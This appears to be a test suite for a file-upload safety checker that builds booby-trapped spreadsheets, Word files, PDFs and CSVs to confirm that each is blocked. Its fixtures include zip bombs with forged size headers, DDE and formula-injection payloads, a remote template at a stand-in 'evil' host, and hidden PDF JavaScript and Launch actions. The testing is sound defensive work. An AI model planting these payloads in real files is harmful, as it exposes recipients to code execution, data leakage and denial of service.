import test from 'node:test';
import assert from 'node:assert/strict';
import { zipSync, unzipSync, strToU8, strFromU8 } from 'fflate';
import ExcelJS from 'exceljs';
import PDFKit from 'pdfkit';
import { PDFDocument } from 'pdf-lib';
import * as docx from 'docx';
import PptxGenJS from 'pptxgenjs';
import { deflateSync } from 'node:zlib';
import { checkFile } from '../src/index.js';

async function xlsx(build) {
  const wb = new ExcelJS.Workbook();
  const ws = wb.addWorksheet('Data');
  ws.addRow(['Name', 'Total']);
  ws.addRow(['Asha', 12]);
  build?.(wb, ws);
  return Buffer.from(await wb.xlsx.writeBuffer());
}
const word = (children) => docx.Packer.toBuffer(new docx.Document({ sections: [{ children }] }));
function edit(buf, change) {
  const files = unzipSync(buf);
  change(files);
  return Buffer.from(zipSync(files));
}
const replace = (files, part, a, b) => {
  const before = strFromU8(files[part]);
  const after = before.replace(a, b);
  assert.notEqual(after, before, `fixture edit did nothing in ${part}`);
  files[part] = strToU8(after);
};
function pdf(build) {
  return new Promise((resolve) => {
    const d = new PDFKit();
    const out = [];
    d.on('data', (c) => out.push(c)).on('end', () => resolve(Buffer.concat(out)));
    build(d);
    d.end();
  });
}
const codes = (r) => r.issues.map((i) => i.code);
async function blocks(buf, code, options) {
  const r = await checkFile(buf, options);
  assert.equal(r.safe, false);
  assert.ok(codes(r).includes(code), `expected ${code}, got ${codes(r)}`);
}
async function passes(buf, type, options) {
  const r = await checkFile(buf, options);
  assert.deepEqual([r.type, r.safe, r.issues], [type, true, []]);
}

test('normal files pass', async () => {
  await passes(await xlsx((wb, ws) => {
    ws.mergeCells('A5:D6');
    ws.getCell('B3').value = { formula: 'SUM(B2:B2)', result: 12 };
    ws.getCell('A8').value = { text: 'site', hyperlink: 'https://example.com' };
    ws.getCell('A9').dataValidation = { type: 'list', formulae: ['"a,b"'] };
    ws.getCell('A10').note = 'hello';
  }), 'xlsx', { filename: 'a.xlsx' });
  await passes(await word([new docx.Paragraph('Hello & welcome'), new docx.Paragraph({ children: [new docx.ExternalHyperlink({ link: 'https://example.com', children: [new docx.TextRun('x')] })] })]), 'docx');
  const p = new PptxGenJS();
  p.addSlide().addText('Hi', { x: 1, y: 1 });
  await passes(await p.write({ outputType: 'nodebuffer' }), 'pptx');
  await passes(await pdf((d) => d.text('Hello').addPage().text('JS and Launch are just words')), 'pdf');
  const lib = await PDFDocument.create();
  lib.addPage().drawText('Hi');
  await passes(Buffer.from(await lib.save()), 'pdf');
  await passes(Buffer.from('name,amount,phone\nAsha,-12.50,+91 98765 43210\n"B, C",3e5,-\n'), 'csv', { filename: 'a.csv' });
});

test('zip bombs', async () => {
  const bomb = edit(await xlsx(), (f) => { f['xl/worksheets/sheet1.xml'] = new Uint8Array(140 * 1024 * 1024).fill(32); });
  await blocks(bomb, 'zip-bomb');
  // Same file, but lying about its size in both headers.
  const liar = Buffer.from(bomb);
  for (let i = 0; i < liar.length - 30; i++) {
    const sig = liar.readUInt32LE(i);
    if (sig === 0x04034b50 && liar.readUInt32LE(i + 22) > 1e8) liar.writeUInt32LE(1000, i + 22);
    if (sig === 0x02014b50 && liar.readUInt32LE(i + 24) > 1e8) liar.writeUInt32LE(1000, i + 24);
  }
  assert.notDeepEqual(liar, bomb);
  await blocks(liar, 'zip-bomb');
  await blocks(edit(await xlsx(), (f) => { f['xl/a.xml'] = new Uint8Array(20 * 1024 * 1024).fill(32); }), 'zip-bomb');
  await blocks(await xlsx(), 'too-many-entries', { limits: { maxEntries: 3 } });
});

test('damaged and disguised archives', async () => {
  const ok = await xlsx();
  await blocks(ok.subarray(0, ok.length - 40), 'corrupt');
  await blocks(edit(ok, (f) => { f['../../etc/x'] = strToU8('x'); }), 'path-traversal');
  await blocks(edit(ok, (f) => { f['XL/workbook.xml'] = f['xl/workbook.xml']; }), 'duplicate-entry');
  await blocks(Buffer.from(zipSync({ 'a.txt': strToU8('x') })), 'unsupported-type');
  await blocks(ok, 'type-mismatch', { filename: 'cv.pdf' });
  await blocks(Buffer.from('MZ\x90 program'), 'unsupported-type', { filename: 'a.xlsx' });
  // A structural failure must not be hidden by allow.
  await blocks(ok.subarray(0, ok.length - 40), 'corrupt', { allow: ['corrupt'] });
});

test('attacks inside Excel files', async () => {
  const ok = await xlsx();
  const sheet = 'xl/worksheets/sheet1.xml';
  await blocks(edit(ok, (f) => replace(f, 'xl/workbook.xml', 'name="Data"', 'name="__proto__"')), 'unsafe-name');
  await blocks(edit(ok, (f) => replace(f, 'xl/workbook.xml', 'name="Data"', 'name="&#95;_proto__"')), 'unsafe-name');
  await blocks(edit(ok, (f) => replace(f, sheet, '</sheetData>', '</sheetData><mergeCells><mergeCell ref="A1:XFD1048576"/></mergeCells>')), 'huge-range');
  await blocks(edit(ok, (f) => replace(f, sheet, '</sheetData>', '<row r="9"><c r="A9"><f>cmd|\'/C calc\'!A0</f></c></row></sheetData>')), 'unsafe-formula');
  await blocks(edit(ok, (f) => replace(f, sheet, '</sheetData>', '<row r="9"><c r="A9"><f>WEBSERVICE("http://x")</f></c></row></sheetData>')), 'unsafe-formula');
  await blocks(edit(ok, (f) => replace(f, sheet, /<worksheet/, '<!DOCTYPE x [<!ENTITY a "b">]><worksheet')), 'xml-entity');
  // The same attack written as UTF-16, or kept in a part that is not named .xml.
  const utf16 = (text) => new Uint8Array(Buffer.from(`\ufeff${text}`, 'utf16le'));
  await blocks(edit(ok, (f) => { f['xl/workbook.xml'] = utf16(strFromU8(f['xl/workbook.xml']).replace('name="Data"', 'name="__proto__"')); }), 'unsafe-name');
  await blocks(edit(ok, (f) => { f['xl/worksheets/sheet1.bin'] = strToU8('<worksheet><mergeCells><mergeCell ref="A1:XFD1048576"/></mergeCells></worksheet>'); }), 'huge-range');
  await blocks(edit(ok, (f) => replace(f, sheet, '<row r="2"', '<row r="99999999999"')), 'huge-range');
  await blocks(edit(ok, (f) => replace(f, sheet, '</sheetData>', '</sheetData><!-- ')), 'corrupt');
  const macro = edit(ok, (f) => { f['xl/vbaProject.bin'] = strToU8('x'); });
  await blocks(macro, 'macro');
  await passes(macro, 'xlsx', { allow: ['macro'] });
});

test('attacks inside Word files', async () => {
  const ok = await word([new docx.Paragraph('Hello')]);
  const rel = (type, target) => (f) => replace(f, 'word/_rels/document.xml.rels', '</Relationships>', `<Relationship Id="z" Type="http://x/${type}" Target="${target}" TargetMode="External"/></Relationships>`);
  await blocks(edit(ok, rel('attachedTemplate', 'http://evil/t.dotm')), 'external-content');
  await blocks(edit(ok, rel('hyperlink', 'file://evil/x')), 'unsafe-link');
  await blocks(edit(ok, (f) => replace(f, 'word/document.xml', '</w:body>', '<w:p><w:r><w:instrText>DDE</w:instrText></w:r><w:r><w:instrText>AUTO c:\\x</w:instrText></w:r></w:p></w:body>')), 'dde-field');
});

test('attacks inside PDF files', async () => {
  const lib = await PDFDocument.create();
  lib.addPage();
  lib.addJavaScript('a', 'app.alert(1)');
  await blocks(Buffer.from(await lib.save()), 'pdf-javascript');
  await blocks(Buffer.from(await lib.save({ useObjectStreams: false })), 'pdf-javascript');
  await blocks(Buffer.from('%PDF-1.7\n1 0 obj<</S/#4aavaScript/J#53(x)>>endobj'), 'pdf-javascript');
  await blocks(Buffer.from('%PDF-1.7\n1 0 obj<</S/Launch/F(x)>>endobj'), 'pdf-launch');
  // Hidden in compressed objects whose dictionary is padded or lies about itself.
  const hidden = deflateSync(Buffer.from('<</S/JavaScript/JS(app.alert(1))>>'));
  for (const dict of [`<</Type/ObjStm/X(${'a'.repeat(6000)})/Filter/FlateDecode>>`, '<</Type/Nothing>>']) {
    await blocks(Buffer.concat([Buffer.from(`%PDF-1.7\n1 0 obj${dict}stream\n`), hidden, Buffer.from('\nendstream endobj')]), 'pdf-javascript');
  }
  await blocks(Buffer.from('%PDF-1.7\n1 0 obj(stream\n)endobj 2 0 obj<</S/JavaScript/JS(x)>>endobj'), 'pdf-javascript');
  const big = deflateSync(Buffer.alloc(140 * 1024 * 1024));
  await blocks(Buffer.concat([Buffer.from('%PDF-1.7\n1 0 obj<</Filter/FlateDecode>>stream\n'), big, Buffer.from('\nendstream endobj')]), 'zip-bomb');
});

test('CSV, old Office files and wrong arguments', async () => {
  await blocks(Buffer.from('a,b\n"=HYPERLINK(""http://x"")",1'), 'csv-formula', { filename: 'a.csv' });
  const r = await checkFile(Buffer.from('a,b\n=A1+1,1'), { filename: 'a.csv' });
  assert.deepEqual([r.safe, codes(r)], [true, ['csv-formula-like']]);
  await blocks(Buffer.from('d0cf11e0a1b11ae10000', 'hex'), 'legacy-office', { filename: 'a.xls' });
  await assert.rejects(checkFile(42), TypeError);
});

test('files that refer to other workbooks only warn', async () => {
  const buf = edit(await xlsx(), (f) => {
    f['xl/externalLinks/_rels/externalLink1.xml.rels'] = strToU8('<Relationships><Relationship Id="a" Type="http://x/externalLinkPath" Target="Book2.xlsx" TargetMode="External"/></Relationships>');
  });
  const r = await checkFile(buf);
  assert.deepEqual([r.safe, codes(r)], [true, ['external-reference']]);
});

test('text built to slow the checker down is handled quickly', async () => {
  const n = 3_000_000;
  const start = Date.now();
  await checkFile(edit(await xlsx(), (f) => { f['xl/worksheets/sheet1.xml'] = strToU8('<f '.repeat(n)); }), { limits: { maxRatio: 1e9 } });
  await checkFile(Buffer.from('a\n=' + ' '.repeat(n) + 'x'), { filename: 'a.csv' });
  await checkFile(Buffer.from('%PDF-1.7\n' + 'stream\nx endstream '.repeat(n / 10)));
  assert.ok(Date.now() - start < 5000, `took ${Date.now() - start} ms`);
});

test('random damage never makes the checker throw', async () => {
  const lib = await PDFDocument.create();
  lib.addPage();
  let seed = 7;
  const rand = (n) => (seed = (seed * 1103515245 + 12345) % 2147483648) % n;
  for (const ok of [await xlsx(), Buffer.from(await lib.save())]) {
    for (let i = 0; i < 400; i++) {
      const bad = Buffer.from(ok);
      for (let j = 0; j < 4; j++) bad[rand(bad.length)] = rand(256);
      const r = await checkFile(bad);
      assert.ok(typeof r.safe === 'boolean' && !codes(r).includes('check-failed'));
    }
  }
});

test('a slow file does not hold up the app, and is stopped at the time limit', async () => {
  // Lies about its size, so it can only be caught by unpacking it.
  const slow = edit(await xlsx(), (f) => { f['xl/worksheets/sheet1.xml'] = strToU8('<row r="1"><c r="A1"><v>1</v></c></row>'.repeat(3_400_000)); });
  for (let i = 0; i < slow.length - 30; i++) {
    const sig = slow.readUInt32LE(i);
    if (sig === 0x04034b50 && slow.readUInt32LE(i + 22) > 1e8) slow.writeUInt32LE(1000, i + 22);
    if (sig === 0x02014b50 && slow.readUInt32LE(i + 24) > 1e8) slow.writeUInt32LE(1000, i + 24);
  }
  let longestPause = 0;
  let last = performance.now();
  const timer = setInterval(() => {
    longestPause = Math.max(longestPause, performance.now() - last);
    last = performance.now();
  }, 5);
  const started = performance.now();
  const [stopped, small] = await Promise.all([checkFile(slow, { timeoutMs: 300 }), checkFile(await xlsx())]);
  clearInterval(timer);
  assert.deepEqual([stopped.safe, codes(stopped)], [false, ['timeout']]);
  assert.equal(small.safe, true);
  assert.ok(performance.now() - started < 2000);
  assert.ok(longestPause < 250, `app was held up for ${Math.round(longestPause)} ms`);
  // The stopped thread is replaced, and the caller's buffer is untouched.
  assert.ok(slow.length > 1000);
  await blocks(slow, 'zip-bomb');
});

test('works in a one-line node command', async () => {
  const { execFile } = await import('node:child_process');
  const { promisify } = await import('node:util');
  const code = `import { checkFile } from ${JSON.stringify(new URL('../src/index.js', import.meta.url).href)};
    console.log(JSON.stringify(await checkFile(Buffer.from('a,b\\n1,2\\n'), { filename: 'a.csv' })));`;
  const { stdout } = await promisify(execFile)(process.execPath, ['--input-type=module', '-e', code]);
  assert.deepEqual(JSON.parse(stdout), { safe: true, type: 'csv', issues: [] });
});

test('checking on the calling thread gives the same answers', async () => {
  const ok = await xlsx();
  const macro = edit(ok, (f) => { f['xl/vbaProject.bin'] = strToU8('x'); });
  for (const file of [ok, macro]) {
    assert.deepEqual(await checkFile(file, { thread: false }), await checkFile(file));
  }
  const many = await Promise.all(Array.from({ length: 40 }, (_, i) => checkFile(i % 2 ? macro : ok)));
  assert.deepEqual(many.map((r) => r.safe), Array.from({ length: 40 }, (_, i) => i % 2 === 0));
  await assert.rejects(checkFile('/no/such/file.xlsx'), { code: 'ENOENT' });
});

test('the browser build gives the same answers', async () => {
  const { readFile } = await import('node:fs/promises');
  const web = await import('../src/web.js');
  web.init(await readFile(new URL('../src/check.wasm', import.meta.url)));
  const ok = await xlsx();
  const macro = edit(ok, (f) => { f['xl/vbaProject.bin'] = strToU8('x'); });
  assert.deepEqual(await web.checkFile(new File([macro], 'a.xlsx')), await checkFile(macro, { filename: 'a.xlsx' }));
  assert.deepEqual(await web.checkFile(ok.buffer.slice(ok.byteOffset, ok.byteOffset + ok.length)), await checkFile(ok));
  await assert.rejects(web.checkFile('a.xlsx'), TypeError);
});
